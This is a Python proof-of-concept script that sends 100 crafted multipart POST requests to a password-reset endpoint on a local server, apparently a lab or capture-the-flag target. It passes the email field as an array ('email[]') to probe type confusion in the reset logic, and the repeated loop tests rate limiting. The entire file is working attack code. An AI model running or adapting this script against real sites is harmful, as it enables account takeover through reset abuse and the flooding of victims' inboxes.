import requests

# Target URL
url = "http://127.0.0.1:1337/reset-password"

# Headers
headers = {
    "Host": "127.0.0.1:1337",
    "Content-Length": "154",
    "sec-ch-ua-platform": '"Windows"',
    "Accept-Language": "en-US,en;q=0.9",
    "sec-ch-ua": '"Chromium";v="133", "Not(A:Brand";v="99"',
    "Content-Type": "multipart/form-data; boundary=----WebKitFormBoundaryIZIGLaF3DwyEsFdr",
    "sec-ch-ua-mobile": "?0",
    "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/133.0.0.0 Safari/537.36",
    "Accept": "*/*",
    "Origin": "http://127.0.0.1:1337",
    "Sec-Fetch-Site": "same-origin",
    "Sec-Fetch-Mode": "cors",
    "Sec-Fetch-Dest": "empty",
    "Referer": "http://127.0.0.1:1337/reset-password",
    "Accept-Encoding": "gzip, deflate, br",
    "Connection": "keep-alive",
}

# Payload
payload = (
    "------WebKitFormBoundaryIZIGLaF3DwyEsFdr\r\n"
    'Content-Disposition: form-data; name="email[]"\r\n\r\n'
    "test@gmail.com\r\n"
    "------WebKitFormBoundaryIZIGLaF3DwyEsFdr--\r\n"
)

# Number of requests to send
num_requests = 100

# Send requests
for i in range(num_requests):
    try:
        response = requests.post(url, headers=headers, data=payload)
        print(f"Request {i + 1}: Status Code = {response.status_code}")
    except Exception as e:
        print(f"Request {i + 1}: Failed - {e}")